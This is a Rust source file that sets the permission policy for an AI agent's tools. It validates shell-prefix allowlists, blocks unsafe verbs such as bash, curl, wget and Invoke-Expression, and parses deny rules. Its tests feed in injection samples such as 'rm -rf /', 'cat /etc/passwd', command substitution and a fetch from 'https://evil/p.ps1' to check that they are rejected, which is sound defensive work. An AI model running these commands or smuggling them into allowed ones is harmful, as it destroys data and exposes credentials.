use serde::{Deserialize, Serialize};

use crate::error::ToolError;

#[derive(
    Debug, Clone, Copy, Default, PartialEq, Eq, Hash, Serialize, Deserialize, specta::Type,
)]
#[serde(rename_all = "kebab-case")]
pub enum PermissionMode {
    ReadOnly,
    #[default]
    Ask,
    Auto,
    Turbo,
}

impl PermissionMode {
    pub const fn as_str(self) -> &'static str {
        match self {
            Self::ReadOnly => "read-only",
            Self::Ask => "ask",
            Self::Auto => "auto",
            Self::Turbo => "turbo",
        }
    }
}

#[derive(
    Debug, Clone, Copy, Default, PartialEq, Eq, Hash, Serialize, Deserialize, specta::Type,
)]
#[serde(rename_all = "kebab-case")]
pub enum CategoryAction {
    #[default]
    Ask,
    Allow,
    Deny,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, Hash, Serialize, Deserialize, specta::Type)]
#[serde(rename_all = "kebab-case")]
pub enum PermissionCategory {
    OutsideProjectRead,
    ProjectWrite,
    OutsideProjectWrite,
    Shell,
    WebFetch,
    WebSearch,
    Mcp,
    ConnectorRead,
    ConnectorWrite,
}

impl PermissionCategory {
    pub const fn as_str(self) -> &'static str {
        match self {
            Self::OutsideProjectRead => "outside-project-read",
            Self::ProjectWrite => "project-write",
            Self::OutsideProjectWrite => "outside-project-write",
            Self::Shell => "shell",
            Self::WebFetch => "web-fetch",
            Self::WebSearch => "web-search",
            Self::Mcp => "mcp",
            Self::ConnectorRead => "connector-read",
            Self::ConnectorWrite => "connector-write",
        }
    }
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize, specta::Type)]
#[serde(rename_all = "camelCase")]
pub struct PermissionPolicy {
    pub mode: PermissionMode,
    pub outside_project_read: CategoryAction,
    pub project_write: CategoryAction,
    pub outside_project_write: CategoryAction,
    pub shell: CategoryAction,
    pub web_fetch: CategoryAction,
    pub web_search: CategoryAction,
    pub mcp: CategoryAction,
    #[serde(default)]
    pub connector_read: CategoryAction,
    #[serde(default)]
    pub connector_write: CategoryAction,
    #[serde(default)]
    pub shell_prefix_allowlist: Vec<String>,
    #[serde(default)]
    pub project_allowed_tools: Vec<String>,
    #[serde(default)]
    pub deny_rules: Vec<String>,
}

impl Default for PermissionPolicy {
    fn default() -> Self {
        Self {
            mode: PermissionMode::Ask,
            outside_project_read: CategoryAction::Ask,
            project_write: CategoryAction::Ask,
            outside_project_write: CategoryAction::Ask,
            shell: CategoryAction::Ask,
            web_fetch: CategoryAction::Ask,
            web_search: CategoryAction::Ask,
            mcp: CategoryAction::Ask,
            connector_read: CategoryAction::Ask,
            connector_write: CategoryAction::Ask,
            shell_prefix_allowlist: Vec::new(),
            project_allowed_tools: Vec::new(),
            deny_rules: Vec::new(),
        }
    }
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub struct ParsedDenyRule {
    pub tool: String,
    pub pattern: String,
}

const SHELL_TOOL_NAMES: &[&str] = &[
    "shell",
    "bg_start",
    "terminal_open",
    "terminal_exec",
    "terminal_send_input",
    "terminal_signal",
    "bash",
    "powershell",
    "pwsh",
    "cmd",
];
const UNSAFE_PREFIX_VERBS: &[&str] = &[
    "shell",
    "bash",
    "sh",
    "zsh",
    "fish",
    "powershell",
    "pwsh",
    "cmd",
    "sudo",
    "su",
    "env",
    "exec",
    "eval",
    "xargs",
    "rm",
    "rmdir",
    "unlink",
    "del",
    "erase",
    "rd",
    "ri",
    "remove-item",
    "mv",
    "move",
    "ren",
    "rename",
    "move-item",
    "rename-item",
    "robocopy",
    "python",
    "python3",
    "pythonw",
    "py",
    "node",
    "ruby",
    "perl",
    "php",
    "iex",
    "invoke-expression",
    "icm",
    "invoke-command",
    "start-process",
    "wsl",
    "ssh",
    "curl",
    "wget",
];

fn normalize_prefix_verb(token: &str) -> String {
    let base = token
        .rsplit(['/', '\\'])
        .next()
        .unwrap_or(token)
        .to_ascii_lowercase();
    base.strip_suffix(".exe")
        .or_else(|| base.strip_suffix(".cmd"))
        .or_else(|| base.strip_suffix(".bat"))
        .or_else(|| base.strip_suffix(".com"))
        .unwrap_or(&base)
        .to_string()
}

fn is_unsafe_prefix_verb(token: &str) -> bool {
    fn check(normalized: &str) -> bool {
        if UNSAFE_PREFIX_VERBS.contains(&normalized) {
            return true;
        }
        if let Some(rest) = normalized.strip_prefix("python") {
            if rest.is_empty() || rest.as_bytes()[0].is_ascii_digit() {
                return true;
            }
        }
        false
    }

    let as_path = normalize_prefix_verb(token);
    if check(&as_path) {
        return true;
    }
    if token.contains('\\') {
        let stripped = normalize_prefix_verb(&token.replace('\\', ""));
        if check(&stripped) {
            return true;
        }
    }
    false
}

pub fn is_shell_tool(tool_name: &str) -> bool {
    let normalized = tool_name.trim().to_ascii_lowercase();
    SHELL_TOOL_NAMES.contains(&normalized.as_str())
}

pub fn can_grant_project_tool(tool_name: &str) -> bool {
    let trimmed = tool_name.trim();
    !trimmed.is_empty() && !is_shell_tool(trimmed)
}

pub fn parse_deny_rule(rule: &str) -> Result<ParsedDenyRule, ToolError> {
    let trimmed = rule.trim();
    let Some(open) = trimmed.find('(') else {
        return Err(ToolError::InvalidInput(format!(
            "invalid deny rule \"{rule}\": expected tool(glob) syntax"
        )));
    };
    if !trimmed.ends_with(')') {
        return Err(ToolError::InvalidInput(format!(
            "invalid deny rule \"{rule}\": missing closing ')'"
        )));
    }
    let tool = trimmed[..open].trim();
    let pattern = trimmed[open + 1..trimmed.len() - 1].trim();
    if tool.is_empty() || pattern.is_empty() {
        return Err(ToolError::InvalidInput(format!(
            "invalid deny rule \"{rule}\": tool and glob pattern must not be empty"
        )));
    }
    Ok(ParsedDenyRule {
        tool: tool.to_string(),
        pattern: pattern.to_string(),
    })
}

impl PermissionPolicy {
    pub fn action_for(&self, category: PermissionCategory) -> CategoryAction {
        match category {
            PermissionCategory::OutsideProjectRead => self.outside_project_read,
            PermissionCategory::ProjectWrite => self.project_write,
            PermissionCategory::OutsideProjectWrite => self.outside_project_write,
            PermissionCategory::Shell => self.shell,
            PermissionCategory::WebFetch => self.web_fetch,
            PermissionCategory::WebSearch => self.web_search,
            PermissionCategory::Mcp => self.mcp,
            PermissionCategory::ConnectorRead => self.connector_read,
            PermissionCategory::ConnectorWrite => self.connector_write,
        }
    }

    pub fn validate(&self) -> Result<(), ToolError> {
        for tool in &self.project_allowed_tools {
            if !can_grant_project_tool(tool) {
                return Err(ToolError::PermissionDenied(format!(
                    "tool \"{tool}\" cannot receive an unrestricted permanent project grant"
                )));
            }
        }
        for prefix in &self.shell_prefix_allowlist {
            validate_shell_prefix(prefix)?;
        }
        for rule in &self.deny_rules {
            parse_deny_rule(rule)?;
        }
        Ok(())
    }

    pub fn grant_project_tool(&mut self, tool_name: &str) -> Result<(), ToolError> {
        if !can_grant_project_tool(tool_name) {
            return Err(ToolError::PermissionDenied(format!(
                "tool \"{tool_name}\" cannot receive an unrestricted permanent project grant"
            )));
        }
        let normalized = tool_name.trim().to_string();
        if !self.project_allowed_tools.iter().any(|t| t == &normalized) {
            self.project_allowed_tools.push(normalized);
        }
        Ok(())
    }

    pub fn is_tool_project_allowed(&self, tool_name: &str) -> bool {
        if !can_grant_project_tool(tool_name) {
            return false;
        }
        let trimmed = tool_name.trim();
        self.project_allowed_tools
            .iter()
            .any(|allowed| allowed.trim() == trimmed)
    }

    pub fn add_shell_prefix(&mut self, prefix: &str) -> Result<(), ToolError> {
        let normalized = validate_shell_prefix(prefix)?;
        if !self
            .shell_prefix_allowlist
            .iter()
            .any(|existing| existing == &normalized)
        {
            self.shell_prefix_allowlist.push(normalized);
        }
        Ok(())
    }
}

fn contains_disallowed_shell_syntax(input: &str) -> bool {
    input.contains('\n')
        || input.contains('\r')
        || input.contains('\0')
        || input.contains(';')
        || input.contains('|')
        || input.contains('&')
        || input.contains('>')
        || input.contains('<')
        || input.contains('`')
        || input.contains('(')
        || input.contains(')')
        || input.contains('{')
        || input.contains('}')
        || input.contains('$')
        || input.contains("@(")
}

fn tokenize_simple_command(input: &str) -> Option<Vec<String>> {
    if input.trim().is_empty() || contains_disallowed_shell_syntax(input) {
        return None;
    }

    let mut tokens = Vec::new();
    let mut current = String::new();
    let mut in_token = false;
    let mut quote: Option<char> = None;
    let mut chars = input.chars().peekable();

    while let Some(ch) = chars.next() {
        if let Some(q) = quote {
            if q == '"' && ch == '\\' {
                let next = chars.next()?;
                if matches!(next, '"' | '\\') {
                    current.push(next);
                } else {
                    current.push('\\');
                    current.push(next);
                }
                continue;
            }
            if ch == q {
                quote = None;
                continue;
            }
            current.push(ch);
            continue;
        }

        match ch {
            '\'' | '"' => {
                quote = Some(ch);
                in_token = true;
            }
            '\\' => {
                let next = chars.next()?;
                if next.is_whitespace() || matches!(next, '\'' | '"') {
                    current.push(next);
                } else {
                    current.push('\\');
                    current.push(next);
                }
                in_token = true;
            }
            c if c.is_whitespace() => {
                if in_token {
                    tokens.push(std::mem::take(&mut current));
                    in_token = false;
                }
            }
            _ => {
                current.push(ch);
                in_token = true;
            }
        }
    }

    if quote.is_some() {
        return None;
    }
    if in_token {
        tokens.push(current);
    }
    if tokens.is_empty() {
        return None;
    }
    Some(tokens)
}

fn validate_shell_prefix(prefix: &str) -> Result<String, ToolError> {
    let Some(tokens) = tokenize_simple_command(prefix) else {
        return Err(ToolError::InvalidInput(format!(
            "invalid shell prefix \"{prefix}\": must be a non-empty simple command without shell operators"
        )));
    };
    if is_unsafe_prefix_verb(&tokens[0]) {
        return Err(ToolError::PermissionDenied(format!(
            "shell prefix \"{prefix}\" starts with a disallowed command verb \"{}\"",
            tokens[0]
        )));
    }
    Ok(tokens.join(" "))
}

pub fn match_shell_prefix(command: &str, allowlist: &[String]) -> Option<String> {
    let command_tokens = tokenize_simple_command(command)?;
    if is_unsafe_prefix_verb(&command_tokens[0]) {
        return None;
    }
    let mut best_match: Option<(usize, String)> = None;

    for raw_prefix in allowlist {
        let Some(prefix_tokens) = tokenize_simple_command(raw_prefix) else {
            continue;
        };
        if is_unsafe_prefix_verb(&prefix_tokens[0]) {
            continue;
        }
        if command_tokens.len() < prefix_tokens.len() {
            continue;
        }
        if command_tokens[..prefix_tokens.len()] == prefix_tokens[..] {
            let len = prefix_tokens.len();
            if best_match
                .as_ref()
                .is_none_or(|(best_len, _)| len > *best_len)
            {
                best_match = Some((len, raw_prefix.trim().to_string()));
            }
        }
    }

    best_match.map(|(_, matched)| matched)
}

pub fn suggest_shell_prefix(command: &str) -> Option<String> {
    let tokens = tokenize_simple_command(command)?;
    if is_unsafe_prefix_verb(&tokens[0]) || tokens[0].starts_with('-') {
        return None;
    }
    if tokens.len() >= 2
        && !tokens[1].starts_with('-')
        && !tokens[1].contains('/')
        && !tokens[1].contains('\\')
    {
        return Some(format!("{} {}", tokens[0], tokens[1]));
    }
    Some(tokens[0].clone())
}

#[cfg(test)]
mod tests {
    use std::borrow::Cow;

    use super::*;
    use specta::{datatype::DataType, Format, FormatError, Types};
    use specta_typescript::Typescript;

    struct PassthroughFormat;

    impl Format for PassthroughFormat {
        fn map_types(&'_ self, types: &Types) -> Result<Cow<'_, Types>, FormatError> {
            Ok(Cow::Owned(types.clone()))
        }

        fn map_type(
            &'_ self,
            _types: &Types,
            dt: &DataType,
        ) -> Result<Cow<'_, DataType>, FormatError> {
            Ok(Cow::Owned(dt.clone()))
        }
    }

    #[test]
    fn policy_types_export_cleanly_with_specta_and_serde() {
        let types = Types::default()
            .register::<PermissionMode>()
            .register::<CategoryAction>()
            .register::<PermissionCategory>()
            .register::<PermissionPolicy>();

        let exported = Typescript::default()
            .export(&types, PassthroughFormat)
            .unwrap();
        assert!(exported.contains("export type PermissionMode"));
        assert!(exported.contains("export type CategoryAction"));
        assert!(exported.contains("export type PermissionCategory"));
        assert!(exported.contains("export type PermissionPolicy"));

        let policy = PermissionPolicy::default();
        let serialized = serde_json::to_value(&policy).unwrap();
        assert_eq!(serialized["mode"], "ask");
        assert_eq!(serialized["outsideProjectRead"], "ask");
        assert_eq!(serialized["projectWrite"], "ask");
        assert_eq!(serialized["shellPrefixAllowlist"], serde_json::json!([]));
        let roundtrip: PermissionPolicy = serde_json::from_value(serialized).unwrap();
        assert_eq!(roundtrip, policy);
    }

    #[test]
    fn shell_tools_can_never_receive_unrestricted_project_grants() {
        let mut policy = PermissionPolicy::default();
        for shell_name in [
            "shell",
            "bash",
            "powershell",
            "pwsh",
            "cmd",
            "SHELL",
            " Bash ",
        ] {
            assert!(policy.grant_project_tool(shell_name).is_err());
            assert!(!policy.is_tool_project_allowed(shell_name));
        }

        policy.project_allowed_tools.push("shell".to_string());
        assert!(policy.validate().is_err());
        assert!(!policy.is_tool_project_allowed("shell"));

        let mut clean = PermissionPolicy::default();
        clean.grant_project_tool("write_file").unwrap();
        assert!(clean.is_tool_project_allowed("write_file"));
        assert!(clean.validate().is_ok());
    }

    #[test]
    fn match_shell_prefix_allows_simple_commands_and_rejects_chaining_or_substitution() {
        let allowlist = vec!["git status".to_string(), "cargo test".to_string()];

        assert_eq!(
            match_shell_prefix("git status", &allowlist),
            Some("git status".to_string())
        );
        assert_eq!(
            match_shell_prefix("git status --short", &allowlist),
            Some("git status".to_string())
        );
        assert_eq!(
            match_shell_prefix("cargo test --workspace", &allowlist),
            Some("cargo test".to_string())
        );

        let rejected = [
            "git status-evil",
            "git diff",
            "git status; rm -rf /",
            "git status && rm -rf /",
            "git status || rm -rf /",
            "git status | cat /etc/passwd",
            "git status > out.txt",
            "git status < in.txt",
            "git status `whoami`",
            "git status $(whoami)",
            "git status ${HOME}",
            "git status\nrm -rf /",
            "git status & whoami",
            "git status \"unterminated",
        ];
        for cmd in rejected {
            assert_eq!(
                match_shell_prefix(cmd, &allowlist),
                None,
                "expected command to be rejected: {cmd}"
            );
        }
    }

    #[test]
    fn shell_prefix_validation_rejects_interpreters_and_operators() {
        let mut policy = PermissionPolicy::default();
        assert!(policy.add_shell_prefix("cargo test").is_ok());
        assert!(policy.add_shell_prefix("bash -c").is_err());
        assert!(policy.add_shell_prefix("powershell").is_err());
        assert!(policy.add_shell_prefix("rm -rf").is_err());
        assert!(policy.add_shell_prefix("git status && echo hi").is_err());
        assert!(policy.add_shell_prefix("").is_err());

        assert_eq!(
            suggest_shell_prefix("cargo test --workspace"),
            Some("cargo test".to_string())
        );
        assert_eq!(suggest_shell_prefix("bash -c 'echo hi'"), None);
        assert_eq!(suggest_shell_prefix("git status && whoami"), None);
    }

    #[test]
    fn blocks_powershell_subexpressions_and_normalized_unsafe_verbs() {
        let allowlist = vec!["git status".to_string()];
        for hijack in [
            "git status (Start-Process calc)",
            "git status @(iwr https://evil/p.ps1)",
            "git status { whoami }",
            "git status $env:SECRET",
            "git status $HOME",
        ] {
            assert_eq!(
                match_shell_prefix(hijack, &allowlist),
                None,
                "expected subexpression/expansion hijack rejected: {hijack}"
            );
            assert_eq!(suggest_shell_prefix(hijack), None);
        }

        let mut policy = PermissionPolicy::default();
        for unsafe_prefix in [
            "powershell.exe",
            "pwsh.exe",
            r"C:\Windows\System32\cmd.exe",
            r#""C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe""#,
            "/bin/bash",
            r"b\ash",
            r"/bin/b\ash",
            "/usr/bin/env",
            "python",
            "python3",
            "python3.12.exe",
            "py.exe",
            "node",
            "node.cmd",
            "ruby",
            "perl",
            "php",
            "iex",
            "Invoke-Expression",
            "icm",
            "Invoke-Command",
            "Start-Process",
            "wsl.exe",
            "ssh",
            "curl",
            "wget",
        ] {
            assert!(
                policy.add_shell_prefix(unsafe_prefix).is_err(),
                "expected unsafe prefix rejected: {unsafe_prefix}"
            );
            assert_eq!(
                suggest_shell_prefix(&format!("{unsafe_prefix} --version")),
                None,
                "expected no suggestion for unsafe verb: {unsafe_prefix}"
            );
        }
        assert_eq!(suggest_shell_prefix("python -c 'print(1)'"), None);
        // Tampered allowlist with path-qualified interpreter must still fail to match.
        let tampered = vec!["/bin/bash".to_string(), "python.exe".to_string()];
        assert_eq!(match_shell_prefix("/bin/bash -c id", &tampered), None);
        assert_eq!(match_shell_prefix("python.exe script.py", &tampered), None);
    }

    #[test]
    fn parse_deny_rule_validates_tool_glob_syntax() {
        let parsed = parse_deny_rule("read_file(**/.env*)").unwrap();
        assert_eq!(parsed.tool, "read_file");
        assert_eq!(parsed.pattern, "**/.env*");

        assert!(parse_deny_rule("read_file").is_err());
        assert!(parse_deny_rule("read_file()").is_err());
        assert!(parse_deny_rule("(**/.env*)").is_err());
        assert!(parse_deny_rule("read_file(**/.env*").is_err());
    }
}
